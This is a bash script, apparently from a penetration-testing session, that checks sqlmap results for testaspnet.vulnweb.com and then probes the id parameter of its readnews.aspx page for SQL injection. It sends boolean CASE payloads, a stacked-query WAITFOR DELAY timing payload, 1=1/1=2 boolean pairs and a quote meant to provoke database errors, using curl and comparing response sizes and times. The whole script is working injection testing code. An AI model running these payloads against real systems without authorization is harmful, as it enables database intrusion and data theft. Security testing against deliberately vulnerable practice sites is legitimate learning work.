set +e
echo "=== FULL SQLMAP LOG (tail) ==="
tail -25 /tmp/sqlmap1.log

echo
echo "=== SQLMAP TARGET/RESULTS ==="
cat /root/.local/share/sqlmap/output/testaspnet.vulnweb.com/target.txt 2>/dev/null | head -10
echo "--- session tables ---"
sqlite3 /root/.local/share/sqlmap/output/testaspnet.vulnweb.com/session.sqlite ".tables" 2>/dev/null
echo "--- stored data rows? ---"
for t in $(sqlite3 /root/.local/share/sqlmap/output/testaspnet.vulnweb.com/session.sqlite ".tables" 2>/dev/null); do
  n=$(sqlite3 /root/.local/share/sqlmap/output/testaspnet.vulnweb.com/session.sqlite "select count(*) from [$t];" 2>/dev/null)
  echo "  $t = $n rows"
done

echo
echo "=== TEST 1: sqlmap CASE payload (does it change response?) ==="
U="http://testaspnet.vulnweb.com/readnews.aspx"
TRUE='(SELECT (CASE WHEN (4454=4454) THEN 1 ELSE (SELECT 8760 UNION SELECT 6081) END))'
FALSE='(SELECT (CASE WHEN (4454=4455) THEN 1 ELSE (SELECT 8760 UNION SELECT 6081) END))'
for LBL in TRUE FALSE; do
  if [ "$LBL" = "TRUE" ]; then P="$TRUE"; else P="$FALSE"; fi
  sz=$(curl -s -o /tmp/t1.bin -w '%{size_download}' --max-time 25 -G --data-urlencode "id=$P" "$U")
  printf '  %-6s size=%s\n' "$LBL" "$sz"
done

echo
echo "=== TEST 2: stacked query WAITFOR (timing differential) ==="
for P in "1" "1;WAITFOR DELAY '0:0:5'--"; do
  T=$(curl -s -o /dev/null -w '%{time_total}' --max-time 30 -G --data-urlencode "id=$P" "$U")
  printf '  payload=%-30s time=%s s\n' "$P" "$T"
done

echo
echo "=== TEST 3: boolean pairs (control, 3 repeats) ==="
for i in 1 2 3; do
  A=$(curl -s -o /dev/null -w '%{size_download}' --max-time 20 "$U?id=1%20and%201=1")
  B=$(curl -s -o /dev/null -w '%{size_download}' --max-time 20 "$U?id=1%20and%201=2")
  echo "  run$i: 1=1 -> $A | 1=2 -> $B | diff=$((A-B))"
done

echo
echo "=== TEST 4: DB error text anywhere? ==="
curl -s --max-time 20 "$U?id=1%27" | grep -oiE 'sql|syntax|ODBC|OleDb|SqlClient|Incorrect|Unclosed' | sort -u | head -5
echo "(empty = no DB error surfaced)"
